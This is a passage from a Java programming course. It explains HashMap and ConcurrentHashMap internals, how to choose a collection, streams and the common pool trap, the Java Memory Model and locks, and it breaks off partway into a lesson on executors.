Fix: C2 had removed the traces. They searched the log of the first minutes after the restart, where the trace was still complete, and set `-XX:-OmitStackTraceInFastThrow` for this job.
```

@@lesson HashMap and ConcurrentHashMap from the inside
This is the most asked data structure in Java interviews. A `HashMap` is an **array of buckets**. The hash code of a key says which bucket to look in. If the keys spread well, a lookup touches one or two objects, whatever the size of the map.

```tree
HashMap
  table: array of buckets, length always a power of two
    bucket 0 | plum
    bucket 1 | apple
    bucket 2 | kiwi, then pear, then lemon: a chain
    bucket 3 | empty
  size | number of entries
  threshold | length x 0.75. Above it, the table doubles
  modCount | counts structural changes, for the iterators
```

Each entry is a `Node` with four fields: `hash`, `key`, `value`, `next`. It takes 32 bytes, plus key and value.

## From key to bucket
```
h      = key.hashCode()
hash   = h ^ (h >>> 16)          // spreading
index  = hash & (length - 1)     // same as hash % length, because length is a power of two
```

Worked for `"asha"` in a table of 16:

| Step | Hex |
|---|---|
| `"asha".hashCode()` | `0x2dd4ab` |
| Upper 16 bits, moved down | `0x00002d` |
| XOR of both | `0x2dd486` |
| `& 15` keeps the last 4 bits | `6` |

**Why spread?** The mask looks only at the lowest bits. Keys whose hash codes differ only in the high bits, such as `0x10000`, `0x20000` and `0x30000`, would all land in bucket 0. After spreading they land in 1, 2 and 3.

`null` is allowed as a key. Its hash is 0.

## get: hit, miss, collision
```flow
get("lemon") > hash = 0x6217cd2 > bucket 2 > kiwi: hash differs, next > pear: hash differs, next > lemon: hash same, equals true > hit
```

1. Empty bucket: **miss**, return `null`. This is one array read.
2. First node: compare the stored hash, then `==`, then `equals`. If they match: **hit**. This is the normal case.
3. Otherwise follow `next` and repeat. `equals` runs only if the full hashes are the same, so it is rare.
4. End of the chain: **miss**.
5. If the bucket is a tree, go left or right by hash: at most O(log n).

A result of `null` can mean "no key" or "the value is null". Ask `containsKey` if it matters.

## put, resize and tree
`put` finds the same place. If the key exists, it replaces the value and returns the old one. If not, it adds the node **at the end** of the chain. Then:

- **Size above threshold** (13th entry in a table of 16): the table doubles to 32.
- **Chain too long** (8 nodes and one more arrives): the bucket becomes a red-black tree, but only if the table has at least **64** buckets. In a smaller table, the map doubles instead, because short tables are the usual reason for collisions.
- A tree that shrinks to 6 nodes or fewer at a resize becomes a chain again.

**The resize is clever.** The new index looks at one more bit of the hash. So each node either stays at index i or moves to **i + old length**. Nothing is hashed again. These two pictures come from a real map on JDK 25, just before and after the 13th entry:

```cells
16 buckets, bucket 2: *kiwi, *pear, *lemon
32 buckets, bucket 2: *kiwi
32 buckets, bucket 18: *pear, *lemon
```

`kiwi` has 0 in the fifth bit and stays. `pear` and `lemon` have 1 there and move to 2 + 16 = 18.

**The worst case, observed.** Keys whose `hashCode` always returns 7:

| Entries | Table | Bucket 7 |
|---|---|---|
| 8 | 16 | Chain of 8 |
| 9 | 32 | Chain of 9, the table doubled instead of building a tree |
| 10 | 64 | Chain of 10, doubled again |
| 11 | 64 | **Tree** of 11 |

With good hash codes, a chain of 8 happens less than once in ten million buckets. So trees are a defence against bad or hostile keys. Adding 5,000 entries (JDK 25, laptop, second round):

```bars
log
Good hash codes: 0.78 ms
All hashes equal, key is Comparable: 14.6 ms
All hashes equal, key not Comparable: 42.2 ms
```

A tree needs an order. If the hashes are equal, it uses `compareTo`. Without `Comparable`, a search may have to look into both halves.

**Size it before you fill it.** `new HashMap<>(1000)` does not hold 1,000 entries without growing: the table has 1,024 buckets and the threshold is 768. Since Java 19, `HashMap.newHashMap(1000)` does the calculation and takes 2,048 buckets.

## Two threads in one HashMap
`HashMap` has no locks. Two threads write into the same empty bucket at the same time, and one node is lost. During a resize it gets worse. Four threads added 100,000 different keys each (JDK 25, one run):

```
HashMap size 272202 found 223254
CHM     size 400000 found 400000
```

Nearly half of the entries are gone, `size` is wrong too, and there was **no exception**. Up to Java 7, a resize reversed the chains. Two threads could build a ring, and `get` then ran for ever at 100% CPU. The code of Java 8 keeps the order, which removes that ring, but the map is still not safe.

## ConcurrentHashMap: no lock to read, one bucket to write
| Case in `put` | What happens |
|---|---|
| Table does not exist | One thread creates it, chosen by compare-and-swap (**CAS**): one step of the CPU that writes only if the old value is still there |
| Bucket is empty | CAS puts the node in. **No lock** |
| Bucket is being moved by a resize | The thread **helps to move** a group of at least 16 buckets, then tries again |
| Bucket has nodes | `synchronized` on the **first node** of this bucket. Other buckets are free |

```graph
node Thread A 0 0 user
node Thread B 0 1 user
node Thread C 0 2 user
node Bucket 3, empty 1 0
node Bucket 7, chain 1 1
node Bucket 9, chain 1 2
Thread A -> Bucket 3, empty: put with CAS
Thread B -> Bucket 7, chain: put, locks this bucket
Thread C -> Bucket 9, chain: get, no lock
```

- **Reads never lock.** `value` and `next` are `volatile`, so a reader sees finished nodes. Many old texts describe 16 "segments". That was Java 7.
- **`size()`** adds up a base counter and several counter cells, like `LongAdder`. While others write, it is only an estimate.
- **`null` is forbidden** for keys and values. With several threads, you could not find out whether `null` means "missing", because the map can change between `get` and `containsKey`.
- Iterators do not throw. They show each element at most once and may or may not show changes made meanwhile.

**Each method is atomic, but two calls are not.** This is the bug to know:

```java
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;

public class Counting {
    static int run(boolean atomic) throws InterruptedException {
        Map<String, Integer> hits = new ConcurrentHashMap<>();
        Runnable work = () -> {
            for (int i = 0; i < 100_000; i++) {
                if (atomic) {
                    hits.merge("/home", 1, Integer::sum);          // one atomic step
                } else {
                    Integer old = hits.get("/home");               // another thread can write
                    hits.put("/home", old == null ? 1 : old + 1);  // between these two lines
                }
            }
        };
        Thread a = new Thread(work), b = new Thread(work);
        a.start(); b.start();
        a.join(); b.join();
        return hits.get("/home");
    }

    public static void main(String[] args) throws InterruptedException {
        System.out.println("get and put: " + run(false));
        System.out.println("merge:       " + run(true));
    }
}
```

One run on JDK 25: `get and put: 123889` and `merge: 200000`. The first line changes with each run, the second never does.

Use `merge`, `compute`, `computeIfAbsent` and `putIfAbsent`. The function runs **while the bucket is locked**. So keep it short, do no HTTP call in it, and do not touch the same map: that throws `IllegalStateException: Recursive update` or blocks.

| | `HashMap` | `Hashtable`, `synchronizedMap` | `ConcurrentHashMap` |
|---|---|---|---|
| Safe with threads | No | Yes, one lock for everything | Yes, lock per bucket |
| Readers wait | Not protected | Yes | No |
| `null` | One key, any values | Hashtable: no | No |
| Iterator during a change | Throws | Throws | Continues |

**For system design:** a `ConcurrentHashMap` is a fine cache for one process. It has no eviction, no lifetime and no protection for a second server. Say when you move from it to Caffeine (size and time limits) or to Redis (shared by all servers).

**Python**'s `dict` keeps entries in one dense array with an index table and no chains, and it remembers insertion order. **C++**'s `unordered_map` uses chains like Java. `std::map` is a tree. The effect on CPU caches is in the CPU Caches and Memory topic.

```real
Where: An API gateway counts requests per customer in memory and sends the totals to the billing system each minute.
Problem: The counters used `get` and then `put` on a `ConcurrentHashMap`. "It is thread safe", said the review. In busy minutes, about 5% of the requests were not billed.
Fix: `computeIfAbsent(customer, k -> new LongAdder()).increment()`. The map operation is atomic, and the adder takes many writers at once.
Problem: `computeIfAbsent` loaded missing prices with an HTTP call. When the price service was slow, unrelated products waited too, because their keys were in the same buckets.
Fix: Store a `CompletableFuture` in the map, which is created quickly, and wait for it outside. Or use Caffeine's async cache, which does this for you.
Story: A race on a plain `HashMap` used as a cache was analysed in 2009. In the resize code of that time, two threads could link two nodes into a ring, so later calls to `get` and `put` on this bucket never ended. The class was built for one thread, so it was not a bug in Java. | https://mailinator.blogspot.com/2009/06/beautiful-race-condition.html
```

@@lesson The other collections, and how to choose
All list, set, map and queue classes are built from three ideas: an **array** that grows, **nodes** with references, or a **tree**. Know the idea and you know the cost of each operation. In the table, O(1) means the same time for any size, O(n) means that the time grows with the number of elements n, and O(log n) means one more step when n doubles.

| Class | Built from | Get | Add | Remove | Order |
|---|---|---|---|---|---|
| `ArrayList` | Array | O(1) by index | O(1) at the end on average, O(n) in the middle | O(n) | As inserted |
| `LinkedList` | Two-way nodes | O(n) by index | O(1) at both ends | O(1) at the ends | As inserted |
| `ArrayDeque` | Circular array | O(1) at the ends | O(1) at both ends | O(1) at the ends | As inserted |
| `HashMap`, `HashSet` | Buckets | O(1) | O(1) | O(1) | None |
| `LinkedHashMap` | Buckets plus a list | O(1) | O(1) | O(1) | Inserted, or last used |
| `TreeMap`, `TreeSet` | Red-black tree | O(log n) | O(log n) | O(log n) | Sorted |
| `PriorityQueue` | Heap in an array | O(1) for the smallest | O(log n) | O(log n) for the smallest, O(n) for any other | Only the smallest is known |
| `ConcurrentHashMap` | Buckets | O(1) | O(1) | O(1) | None |
| `ConcurrentSkipListMap` | Skip list | O(log n) | O(log n) | O(log n) | Sorted, safe with threads |
| `CopyOnWriteArrayList` | Array, copied for each write | O(1) by index | O(n) | O(n) | As inserted |

## ArrayList: growing by half
`new ArrayList<>()` has no array yet. The first `add` creates one with 10 cells. When it is full, a new array 1.5 times as large is made and everything is copied:

```cells
Capacity after each growth: 10, 15, 22, 33, 49, 73, 109, 163
```

Is that expensive? For one million elements, the list grows 29 times and copies 2,430,972 references in total. That is 2.4 copies per element: **amortised O(1)**. If you know the size, `new ArrayList<>(1_000_000)` avoids it. The array never shrinks by itself; `trimToSize()` does it.

`remove(0)` moves all others one to the left. Removing many elements one by one is O(n²). `removeIf` does it in one pass.

## LinkedList: right in theory, slow in practice
A node takes 24 bytes per element, against 4 for a reference in an array. And the nodes lie anywhere in the heap, so each step can be a cache miss of roughly 100 ns. A 64-byte cache line holds 16 references of an array.

Measured with JDK 25 on a laptop:

| | `ArrayList` | `LinkedList` |
|---|---|---|
| Add up 3 million elements | 7 ms | 16 ms |
| Insert 5,000 elements in the middle of 100,000 | 57 ms | 575 ms |

The first line is the friendly case, because the nodes were created one after the other and lie next to each other in memory. The second line surprises people: inserting in the middle is what `LinkedList` is said to be good at. But it must walk 50,000 nodes to get there, while `ArrayList` moves one block of memory with a fast copy.

"Insert in the middle is O(1)" is only true if you already stand there with an iterator. Finding the place is O(n). As a queue or a stack, use `ArrayDeque`: a circular array with a head and a tail.

## Sorted and first
**`TreeMap`** keeps keys in a red-black tree. One million keys need about 20 comparisons per lookup. Its reason to exist is **questions about neighbours**: `floorKey`, `ceilingEntry`, `subMap`. Examples: "which price is valid at 14:30?" or a consistent hash ring. It uses `compareTo` and never `equals`. If `compareTo` says 0, the two keys are the same key.

**`PriorityQueue`** is a binary heap in an array. The children of index i are at 2i + 1 and 2i + 2. The first is always the smallest. **Iterating it does not give sorted order**, only repeated `poll` does.

```cells
Array of the heap: *1, 3, 2, 7, 4, 9
Index: 0, 1, 2, 3, 4, 5
```

**`HashSet`** is a `HashMap` where all values are the same dummy object. It has the same costs and the same bugs with bad keys.

## LinkedHashMap as an LRU cache
It is a `HashMap` whose nodes also form a list. With `accessOrder = true`, each `get` moves the entry to the end. The first entry is then the least recently used one:

```java
import java.util.ConcurrentModificationException;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

public class Lru {
    static class LruCache<K, V> extends LinkedHashMap<K, V> {
        private final int max;
        LruCache(int max) {
            super(16, 0.75f, true);                 // true = order by last access
            this.max = max;
        }
        @Override protected boolean removeEldestEntry(Map.Entry<K, V> eldest) {
            return size() > max;                    // asked after each new entry
        }
    }

    public static void main(String[] args) {
        Map<String, Integer> cache = new LruCache<>(3);
        cache.put("a", 1); cache.put("b", 2); cache.put("c", 3);
        cache.get("a");                             // hit: a becomes the newest
        cache.put("d", 4);                          // b is the oldest and leaves
        System.out.println(cache.keySet());

        List<Integer> list = new ArrayList<>(List.of(1, 2, 3, 4));
        try {
            for (Integer x : list) if (x == 2) list.remove(x);
        } catch (ConcurrentModificationException e) {
            System.out.println("fail-fast");
        }
        list = new ArrayList<>(List.of(1, 2, 3, 4));
        for (Integer x : list) if (x == 3) list.remove(x);
        System.out.println(list + " and no exception");
        list.removeIf(x -> x % 2 == 0);             // the right way
        System.out.println(list);
    }
}
```

```
[c, a, d]
fail-fast
[1, 2, 4] and no exception
[1]
```

This cache is not safe with threads, and a lock around it makes even `get` exclusive, because `get` changes the order. For real services use Caffeine. The hand-made version with its own list is in Case Studies, the lesson "LRU cache (low-level design)".

## Fail-fast, weakly consistent, snapshot
| Behaviour | Classes | During a change by others |
|---|---|---|
| **Fail-fast** | `ArrayList`, `HashMap` and most others | `ConcurrentModificationException`, usually |
| Weakly consistent | `ConcurrentHashMap`, `ConcurrentLinkedQueue` | Goes on, may show the change |
| Snapshot | `CopyOnWriteArrayList` | Shows the old state to the end |

Fail-fast works with a counter, `modCount`. The iterator remembers it and compares in `next()`. It is a help for finding bugs, not a guarantee. The third output line shows it: after removing the second-last element, `hasNext()` says "finished" before anybody compares, and element 4 is **silently skipped**. One thread is enough for this error, despite its name.

`CopyOnWriteArrayList` copies the whole array for each write. It is right for a listener list with 5 entries that is read a million times, and wrong for anything that grows.

## Unmodifiable and immutable
`List.of(...)` and `List.copyOf(...)` are immutable and reject `null`. `Collections.unmodifiableList(x)` is only a **view**: if somebody changes `x`, the view changes. `Arrays.asList` has a fixed size but writes through to the array. Java 21 added `getFirst`, `getLast` and `reversed` to all ordered collections.

## Choosing
```tree
What do you ask?
  "The value for this key" | HashMap. Several threads: ConcurrentHashMap
  "Next smaller, between" | TreeMap
  "All in order, by index" | ArrayList
  "Oldest first or newest first" | ArrayDeque
  "The smallest next" | PriorityQueue
  "Is it there?" | HashSet. For enums: EnumSet
  "Give work to other threads" | ArrayBlockingQueue, with a limit
```

```real
Where: A dispatch system for couriers keeps open orders in memory and picks the most urgent one many times per second.
Problem: The list was sorted again after each new order. With 50,000 open orders, each insert cost several milliseconds, and new orders arrived faster than that.
Fix: A `PriorityQueue` needs at most about 16 comparisons per insert. When an order is cancelled, mark it and skip it at `poll`, because `remove(Object)` on this queue is O(n).
Problem: "Remove finished orders in the loop" threw `ConcurrentModificationException` for some lists and not for others. In one case, it silently skipped the last order, which was never delivered.
Fix: `orders.removeIf(Order::isFinished)`. One pass, no exception, nothing skipped.
```

@@lesson Lambdas and streams: how they run, and the shared pool trap
A **lambda** is a short way to write an object with one method. A **stream** is a pipeline that pulls elements through a chain of such objects. Both look like magic until you see what is executed.

## What a lambda becomes
`Predicate<Order> big = o -> o.cents() > 5000;` does not create a class file. This happens:

1. `javac` puts the body into a private static method, such as `lambda$main$0`.
2. At the place of the lambda, it writes one `invokedynamic` instruction.
3. The **first** time this instruction runs, the JVM calls `LambdaMetafactory`. It spins a small hidden class that implements `Predicate` and calls the method from step 1.
4. The instruction is now linked to the result. Later runs go straight there.

| Lambda | Objects created |
|---|---|
| Captures nothing | One, created once and used again (in HotSpot) |
| Captures a local variable | A new small object at each run, often removed by escape analysis |
| Uses `this` or a field | The same, and it keeps the whole outer object alive |

The first use costs some milliseconds in total for the machinery, which is part of the slow start of modern Java programs. The target must be a **functional interface**, one with a single abstract method: `Function`, `Predicate`, `Supplier`, `Consumer`, `Comparator`, `Runnable`.

## A stream is lazy
```flow
source: list, range, file > intermediate steps: filter, map, sorted > terminal step: collect, sum, findFirst
```

Intermediate steps only build a description. Nothing happens until the terminal step. Then **each element goes through the whole chain**, one after the other, and not each step over the whole list:

```java
import java.util.Comparator;
import java.util.List;
import java.util.Map;
import java.util.stream.Collectors;

public class Streams {
    record Order(String city, long cents) {}

    public static void main(String[] args) {
        int first = List.of(1, 2, 3, 4, 5, 6).stream()
                .filter(n -> { System.out.print("f" + n + " "); return n % 2 == 0; })
                .map(n -> { System.out.print("m" + n + " "); return n * 10; })
                .filter(n -> n > 20)
                .findFirst().orElseThrow();
        System.out.println("-> " + first);

        List<Order> orders = List.of(new Order("Pune", 500), new Order("Delhi", 900),
                new Order("Pune", 700), new Order("Goa", 100));

        Map<String, Long> perCity = orders.stream()
                .collect(Collectors.groupingBy(Order::city, Collectors.summingLong(Order::cents)));

        List<String> top = perCity.entrySet().stream()
                .sorted(Map.Entry.<String, Long>comparingByValue(Comparator.reverseOrder()))
                .limit(2)
                .map(Map.Entry::getKey)
                .toList();
        System.out.println(top);
    }
}
```

```
f1 f2 m2 f3 f4 m4 -> 40
[Pune, Delhi]
```

Read the first line: 1 is filtered out. 2 passes and becomes 20, which the second filter drops. 3 is filtered out, 4 becomes 40, and the stream **stops**. 5 and 6 are never looked at. This is short-circuiting.

`sorted` breaks the flow, because it needs all elements in memory before the first one can go on. `distinct` lets each new element pass at once, but remembers all it has seen. `limit` after `sorted` therefore does not save memory.

| Operation | Kind | Remember |
|---|---|---|
| `filter`, `map`, `flatMap`, `peek` | Lazy, no memory | `peek` is for debugging and may be skipped |
| `sorted` | Lazy, but holds all | Never on an endless stream |
| `distinct` | Lazy, remembers every different element | Memory grows with the number of different elements |
| `findFirst`, `anyMatch`, `limit` | Stops early | |
| `collect`, `toList`, `reduce`, `forEach` | Runs everything | `toList()` (Java 16) gives an unmodifiable list |

Three frequent errors:

- A stream can be used once. A second terminal step gives `IllegalStateException`.
- `Collectors.toMap` throws `IllegalStateException` on a duplicate key. Pass a merge function: `toMap(Order::city, Order::cents, Long::sum)`.
- `Files.lines(path)` keeps a file open. Put it in `try`-with-resources.

**Fast or slow?** On small collections a plain loop is somewhat faster. In a service that waits for a database, nobody can measure the difference. Choose what reads better. For numbers, use `IntStream` or `mapToLong`, because `Stream<Integer>` boxes every value. Java 24 added `gather`, for own intermediate steps such as fixed windows.

## Parallel streams: one pool for the whole process
`parallel()` splits the source, works on the parts in threads and joins the results. All parallel streams in the JVM share **one** pool: `ForkJoinPool.commonPool()`. It has one thread fewer than the machine has CPUs, and the calling thread helps. `CompletableFuture.supplyAsync` without an executor uses the same pool.

```graph
node Request 1 0 0 user
node Request 2 0 2 user
node Common pool, 3 threads 1 1
node Slow HTTP service 2 0 bad
node CPU work 2 2
Request 1 -> Common pool, 3 threads: parallel, HTTP inside
Request 2 -> Common pool, 3 threads: parallel sum
Common pool, 3 threads -> Slow HTTP service: all 3 threads wait
Common pool, 3 threads -> CPU work: nobody left
```

So a blocking call in one parallel stream slows down everything else that uses the pool. The following program proves it. It starts slow work in the common pool and then measures a small calculation:

```java
import java.util.concurrent.CompletableFuture;
import java.util.concurrent.ForkJoinPool;

public class CommonPool {
    static void sleep(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException e) { Thread.currentThread().interrupt(); }
    }

    static long askPool() {
        long start = System.nanoTime();
        CompletableFuture.supplyAsync(() -> 6 * 7).join();        // no executor given: common pool
        return (System.nanoTime() - start) / 1_000_000;
    }

    public static void main(String[] args) {
        int threads = ForkJoinPool.getCommonPoolParallelism();
        System.out.println("common pool threads: " + threads);
        System.out.println("idle pool: " + askPool() + " ms");
        for (int i = 0; i < threads; i++) CompletableFuture.runAsync(() -> sleep(1000));   // "HTTP calls"
        System.out.println("busy pool: " + askPool() + " ms");
    }
}
```

On a laptop with 12 threads, JDK 25:

```
common pool threads: 11
idle pool: 4 ms
busy pool: 1002 ms
```

Multiplying 6 by 7 took one second, because it stood in the queue behind eleven sleeping tasks.

When is `parallel()` right? All of these must be true:

1. The work is pure CPU, with no waiting and no locks.
2. There is a lot of it: at least some 100 microseconds in total, better milliseconds.
3. The source splits well: arrays, `ArrayList`, ranges. `LinkedList`, `Files.lines` and `iterate` split badly.
4. The machine has free CPUs. In a web server, other requests already use them.

In a container with 1 or 2 CPUs, the common pool has **one** thread. A single blocked task then stops every other user of the pool: the test above gave the same 1,001 ms there after only one sleeping task. (Before Java 25, `CompletableFuture` started a new thread per task in this case.) Code that was tested on a laptop with 12 threads behaves differently in a pod.

**For system design:** parallel streams are for a batch job on one machine. In a request, waiting for several services at once is a job for virtual threads or `CompletableFuture` with an own pool.

**Python** generators are lazy in the same way. **C++20** ranges are too, and they are resolved at compile time.

```real
Where: A travel site asks eight partners for prices and shows the cheapest offer.
Problem: The code was `partners.parallelStream().map(this::askPartner)`. It was fast on laptops with 12 threads. In the pod with 2 CPUs, the common pool has one thread, so with the caller only two calls ran at once, and the page took four times as long as the slowest partner.
Fix: Start one virtual thread for each call, with a timeout for each partner. The number of CPUs then plays no role.
Problem: The PDF export in the same service became slow whenever one partner was slow. Both used the common pool without knowing it.
Fix: Never let work that waits run in the common pool. Pass an own executor to every `supplyAsync`. In code review, search for `supplyAsync(` with one argument and for `parallel`.
```

@@lesson Monitors, the Java Memory Model and java.util.concurrent locks
Races, deadlocks, barriers and compare-and-swap in general are in the topic Concurrency. This lesson is about what Java builds from them: the lock inside every object, the exact promises between threads, and the classes in `java.util.concurrent`.

## synchronized: a lock in every object
Any object can be a lock. `synchronized (x) { ... }` compiles to `monitorenter` and `monitorexit`, plus a hidden exception handler, so the lock is always released. A `synchronized` method uses `this`, a static one uses the `Class` object. The lock is **reentrant**: a thread that has it may enter again.

The lock state is the last two bits of the **mark word** in the object header:

| Bits | State | What happened |
|---|---|---|
| `01` | Unlocked | Normal object |
| `00` | **Light lock** | One thread took it with a single compare-and-swap. No operating system |
| `10` | **Heavy lock** (inflated) | Threads competed, or somebody called `wait()`. A separate `ObjectMonitor` manages queues |

```flow
01 unlocked > first thread: CAS on the mark word > 00 light > second thread comes: spins a little, then inflates > 10 heavy, waiters sleep in the kernel
```

An `ObjectMonitor` has an owner, a counter for re-entry, an **entry list** (threads that want the lock, state `BLOCKED`) and a **wait set** (threads that called `wait()`, state `WAITING`).

| Version | Change |
|---|---|
| Up to 14 | **Biased locking**: the object remembered one thread, which could enter without any CAS |
| 15 | Biased locking off by default and deprecated (JEP 374). Its cost was higher than its use with modern code. Books that explain it describe the past |
| 24 | Virtual threads no longer hold their carrier when they block on `synchronized` (JEP 491) |
| Checked in 25 | The default light lock keeps a small list of locked objects in the thread, and no longer a pointer to the stack in the header |

### wait and notify
`wait()` releases the lock and sleeps in the wait set. `notify()` moves one thread from there to the entry list. It must first get the lock again. Three rules: hold the lock, wait in a `while` loop, prefer `notifyAll`. New code uses `BlockingQueue`, `CountDownLatch` or `Condition` instead.

| | `wait()` | `sleep()` |
|---|---|---|
| Class | `Object` | `Thread` |
| Needs the lock | Yes | No |
| Releases the lock | **Yes** | **No** |
| Ends by | `notify`, timeout, interrupt | Time, interrupt |

## The Java Memory Model
Without a rule, another thread may see your write late, never, or in another order. The reasons are the JIT and the CPU. This is not theory:

```java
public class Hang {
    static boolean stop;                                  // not volatile

    public static void main(String[] args) throws InterruptedException {
        Thread worker = new Thread(() -> {
            long n = 0;
            while (!stop) n++;
            System.out.println("saw it after " + n);
        });
        worker.setDaemon(true);
        worker.start();
        Thread.sleep(500);
        stop = true;
        worker.join(2000);
        System.out.println("still running: " + worker.isAlive());
    }
}
```

JDK 25 prints `still running: true`. The worker never sees the change. With `-Xint` (interpreter only), it stops at once. So the CPU cache is not guilty here: C2 saw that the loop does not change `stop`, read it **once** and made an endless loop. The model allows that. `static volatile boolean stop` repairs it.

The **Java Memory Model** (chapter 17 of the language specification) says when a write *must* be visible: when it **happens-before** the read.

| This | happens-before this |
|---|---|
| An action | Every later action in the same thread |
| Unlock of a monitor | Every later lock of the **same** monitor |
| Write of a `volatile` field | Every later read of the same field |
| `Thread.start()` | Everything in the started thread |
| Everything in a thread | The return of `join()` on it |
| Putting into a concurrent collection or completing a future | Taking it out, or `get()` |

It is transitive. That is why one `volatile` flag can publish a whole object that was filled before.

**final fields** have their own promise: if the constructor ends without giving `this` away, every thread that sees the object sees the finished `final` fields, **even without any lock**. This makes immutable objects and records safe to share. `this` escapes when a constructor registers a listener or starts a thread.

**`long` and `double`** without `volatile` may be written in two halves, says the specification. On 64-bit HotSpot this does not happen, but the ordering problem remains.

## Atomics, VarHandle, LongAdder
`AtomicLong`, `AtomicReference` and their relatives do compare-and-swap in a loop. Under them lies **`VarHandle`** (Java 9), which gives the same on a normal field without an extra object, and lets you choose the strength:

| Mode | Promise | Example of use |
|---|---|---|
| plain | None | Normal field |
| opaque | The write arrives at some time, no tearing | Progress counter |
| acquire / release | Everything before the release is visible after the acquire | Publishing an object |
| volatile | The same, plus one total order | Default choice |

**`LongAdder`** spreads a counter over several cells, one per busy thread, and `sum()` adds them. Each cell is marked `@Contended`: the JVM puts empty space around it, so no two cells share a cache line. This prevents false sharing (see the topic CPU Caches and Memory). In your own classes, the annotation needs `-XX:-RestrictContended`, and `--add-exports` for the compiler, because its package is internal.

Each thread adds 2 million times (JDK 25, 12-thread laptop, second round):

| | 1 thread | 8 threads |
|---|---|---|
| `synchronized` | 42 ms | 2,205 ms |
| `ReentrantLock` | 46 ms | 561 ms |
| `AtomicLong` | 22 ms | 495 ms |
| `LongAdder` | 28 ms | **36 ms** |

Without competition all are cheap: about 20 ns for a lock. The expensive thing is **competition**, not the lock. Do not remove locks that nobody fights for.

## AQS: the engine inside the locks
`ReentrantLock`, `Semaphore`, `CountDownLatch` and `ReentrantReadWriteLock` share one base class, **`AbstractQueuedSynchronizer`**. It has an `int state`, changed by CAS, and a queue of waiting threads.

1. `lock()`: CAS `state` from 0 to 1. Success: you are the owner. This is the fast path.
2. Already the owner: `state` + 1.
3. Otherwise: put a node at the end of the queue and `park()`. The thread sleeps.
4. `unlock()`: `state` - 1. At 0, wake the first in the queue.

```cells
state = 1, owner = T1. Queue: *T4 parked, T7 parked, T9 parked
```

`Semaphore` uses `state` for the free permits and `CountDownLatch` for the remaining count. An **unfair** lock (default) lets a newcomer try step 1 before the sleeping ones. That is faster, because waking a thread takes many microseconds. `new ReentrantLock(true)` is fair and slower.

| Lock | Choose it when |
|---|---|
| `synchronized` | The normal case. Short, cannot be forgotten |
| `ReentrantLock` | You need `tryLock` with a time limit, an interruptible wait or several conditions |
| `ReentrantReadWriteLock` | Many readers, long reads, few writes. For short reads its own counter becomes the bottleneck |
| `StampedLock` | Very many short reads: read **without** a lock and check afterwards. Not reentrant |

The optimistic read of `StampedLock`:

```java
import java.util.concurrent.locks.StampedLock;

public class Position {
    private final StampedLock lock = new StampedLock();
    private double x, y;

    void move(double dx, double dy) {
        long stamp = lock.writeLock();
        try { x += dx; y += dy; } finally { lock.unlockWrite(stamp); }
    }

    double distance() {
        long stamp = lock.tryOptimisticRead();     // no lock, only a version number
        double cx = x, cy = y;                     // copy first
        if (!lock.validate(stamp)) {               // a writer came in between
            stamp = lock.readLock();
            try { cx = x; cy = y; } finally { lock.unlockRead(stamp); }
        }
        return Math.sqrt(cx * cx + cy * cy);
    }

    public static void main(String[] args) {
        Position p = new Position();
        p.move(3, 4);
        System.out.println(p.distance());          // 5.0
    }
}
```

**For system design:** a Java lock protects one process. With two pods you need the database or another shared system. Inside a process, first ask whether the data can belong to one thread or be immutable. Then no lock is needed.

**Python** has no memory model for the program to use directly: use `Lock` and `Event`. In **C++**, a data race is undefined behaviour, so anything may happen. In Java, a race gives old values, but never invented ones (apart from the halves of a `long` or `double`, as above).

```real
Where: The stock service of a shop. Counters for metrics, a cache of settings, and a lock around the reservation of an item.
Problem: The settings were loaded again by a timer thread into a normal field. On the test system the change was visible at once. In production, one worker loop used the old value for days.
Fix: Make the settings an immutable record and hold it in a `volatile` field. The timer replaces the whole object, and readers see either the old one or the new one, never a mix.
Problem: Under load, p99 rose to 900 ms with CPU at 30%. Thread dumps showed 180 threads `BLOCKED (on object monitor)` at one `synchronized` method, which wrote a line to a remote log inside the lock.
Fix: Hold the lock only for the change in memory, and send the log afterwards from a queue. Measure with JFR (Java Flight Recorder, the event recorder inside the JVM): the event `jdk.JavaMonitorEnter` lists each long wait together with the place in the code.
```

@@lesson Executors, futures and the ways they fail silently
How many threads a pool should have, and the order "core, queue, maximum, reject", are explained in the topic Concurrency, lesson "Thread pools: how many workers, and what happens when they are all busy". Here is what is special in Java: which factory methods are dangerous, where exceptions disappear, and what `CompletableFuture` really does.

## The life of a thread
```graph
node NEW 0 0
node RUNNABLE 1 0
node TERMINATED 2 0
node BLOCKED 0 1
node WAITING 1 1
node TIMED_WAITING 2 1
NEW -> RUNNABLE: start()
RUNNABLE -> TERMINATED: run() ends
RUNNABLE -> BLOCKED: wants a monitor
RUNNABLE -> WAITING: wait, join, park
RUNNABLE -> TIMED_WAITING: sleep
```

From the three lower states a thread returns to `RUNNABLE`. The trap: **`RUNNABLE` does not mean "uses the CPU"**. A thread that waits for bytes from a socket is `RUNNABLE` for Java, because the waiting happens in the kernel.

A platform thread is a thread of the operating system. It costs some 10 to 100 microseconds to create, and a stack. So threads are reused in pools. There is no safe way to kill one. `interrupt()` sets a flag and wakes blocking methods, which then throw `InterruptedException`. The code must cooperate.

## Which factory method, and why the experts avoid them
| Method | Core, maximum | Queue | Danger |
|---|---|---|---|
| `newFixedThreadPool(n)` | n, n | Unlimited | Tasks pile up until the memory is full |
| `newSingleThreadExecutor()` | 1, 1 | Unlimited | The same |
| `newCachedThreadPool()` | 0, 2^31 - 1 | None (direct handover) | Thousands of threads at a peak |
| `newScheduledThreadPool(n)` | n | Unlimited | A task that throws is never run again |
| `newWorkStealingPool()` | CPUs | One per worker | Threads are daemons: the JVM may exit before the work is done |
| `newVirtualThreadPerTaskExecutor()` | No limit | None | No protection for what is behind it |

In production, write the constructor and choose the limits yourself:

```java
import java.util.concurrent.ArrayBlockingQueue;
import java.util.concurrent.Executors;
import java.util.concurrent.Future;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.ThreadPoolExecutor;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

public class Pools {
    public static void main(String[] args) throws Exception {
        AtomicInteger number = new AtomicInteger();
        ThreadPoolExecutor pool = new ThreadPoolExecutor(
                4, 4, 0, TimeUnit.SECONDS,
                new ArrayBlockingQueue<>(100),                              // a limit
                task -> new Thread(task, "mail-" + number.incrementAndGet()), // a name for the thread dump
                new ThreadPoolExecutor.CallerRunsPolicy());                 // what to do when full

        Future<?> lost = pool.submit(() -> { throw new IllegalStateException("nobody sees this"); });
